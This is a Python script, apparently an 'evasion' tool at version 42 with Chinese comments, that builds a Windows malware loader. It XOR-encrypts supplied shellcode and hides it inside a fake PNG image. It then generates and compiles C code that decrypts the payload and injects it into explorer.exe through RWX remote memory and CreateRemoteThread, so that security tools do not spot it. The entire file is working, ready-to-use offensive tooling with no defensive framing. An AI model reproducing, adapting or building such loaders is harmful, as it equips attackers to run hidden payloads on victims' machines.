#!/usr/bin/env python3
"""
v42 - 进程注入到 explorer.exe
不在本进程执行 RWX，注入到 explorer.exe
"""

import os
import sys
import struct


def xor_encrypt(data, key):
    result = bytearray()
    key_len = len(key)
    for i, byte in enumerate(data):
        result.append(byte ^ key[i % key_len])
    return bytes(result)


def generate_loader(shellcode_path, output_path):
    with open(shellcode_path, 'rb') as f:
        shellcode = f.read()

    key = os.urandom(16)
    encrypted = xor_encrypt(shellcode, key)

    png_header = bytes([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A])
    ihdr_data = struct.pack('>II', 1, 1) + b'\x08\x02\x00\x00\x00'
    ihdr_chunk = struct.pack('>I', 13) + b'IHDR' + ihdr_data + struct.pack('>I', 0)
    idat_chunk = struct.pack('>I', len(encrypted)) + b'IDAT' + encrypted + struct.pack('>I', 0)
    iend_chunk = struct.pack('>I', 0) + b'IEND' + struct.pack('>I', 0)
    png_data = png_header + ihdr_chunk + idat_chunk + iend_chunk

    img_name = os.path.splitext(os.path.basename(output_path))[0] + '_bg.png'
    img_path = os.path.join(os.path.dirname(output_path) or '.', img_name)

    with open(img_path, 'wb') as f:
        f.write(png_data)

    key_hex = key.hex()

    c_code = r'''
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <tlhelp32.h>

static const char kx[] = "''' + key_hex + r'''";

static DWORD find_process(const char *name) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 pe = { .dwSize = sizeof(pe) };
    if (Process32First(hSnap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                CloseHandle(hSnap);
                return pe.th32ProcessID;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return 0;
}

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR cmd, int show) {
    BYTE key[16];
    int i;
    char path[MAX_PATH];
    char imgPath[MAX_PATH];
    HANDLE hFile;
    DWORD fileSize, dataSize, read;
    BYTE* pBuf;
    DWORD old;
    DWORD pid;
    HANDLE hProc;
    LPVOID remoteBuf;
    HANDLE hThread;

    for (i = 0; i < 16; i++) {
        unsigned int v = 0;
        sscanf(kx + i * 2, "%02x", &v);
        key[i] = (BYTE)v;
    }

    GetModuleFileNameA(NULL, path, MAX_PATH);
    strcpy(imgPath, path);
    char *dot = strrchr(imgPath, '.');
    if (dot) strcpy(dot, "_bg.png");

    hFile = CreateFileA(imgPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 1;

    fileSize = GetFileSize(hFile, NULL);
    if (fileSize <= 45) { CloseHandle(hFile); return 1; }
    dataSize = fileSize - 45;

    pBuf = (BYTE*)VirtualAlloc(NULL, dataSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pBuf) { CloseHandle(hFile); return 1; }

    SetFilePointer(hFile, 41, NULL, FILE_BEGIN);
    read = 0;
    ReadFile(hFile, pBuf, dataSize, &read, NULL);
    CloseHandle(hFile);

    if (read == 0) return 1;

    for (i = 0; i < (int)read; i++) {
        pBuf[i] = pBuf[i] ^ key[i % 16];
    }

    Sleep(2000);

    pid = find_process("explorer.exe");
    if (!pid) return 1;

    hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) return 1;

    remoteBuf = VirtualAllocEx(hProc, NULL, read, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteBuf) { CloseHandle(hProc); return 1; }

    WriteProcessMemory(hProc, remoteBuf, pBuf, read, NULL);

    hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)remoteBuf, NULL, 0, NULL);
    if (hThread) {
        CloseHandle(hThread);
    }

    CloseHandle(hProc);
    VirtualFree(pBuf, 0, MEM_RELEASE);

    return 0;
}
'''

    c_file = output_path + '.c'

    with open(c_file, 'w', encoding='utf-8') as f:
        f.write(c_code)

    vcvars = r'C:\Program Files\Microsoft Visual Studio\2022\Professional\VC\Auxiliary\Build\vcvars64.bat'
    cmd_str = f'cmd /c "\"{vcvars}\" >nul 2>&1 && cl.exe /nologo /O2 /MT /Fe:{output_path} {c_file} /link /SUBSYSTEM:WINDOWS /MACHINE:X64"'

    print(f"[*] MSVC 编译...")
    ret = os.system(cmd_str)

    for f in [c_file, output_path + '.obj']:
        try:
            if os.path.exists(f):
                os.remove(f)
        except:
            pass

    if os.path.exists(output_path):
        size = os.path.getsize(output_path)
        print(f"[+] v42: {output_path} ({size} 字节)")
        print(f"    PNG: {img_path}")
        print(f"    注入 explorer.exe 执行")
    else:
        print("[-] 编译失败")


if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("用法: python evasion_v42.py <shellcode.bin> [output.exe]")
        sys.exit(1)

    shellcode_path = sys.argv[1]
    output_path = sys.argv[2] if len(sys.argv) > 2 else 'ev_v42.exe'

    generate_loader(shellcode_path, output_path)
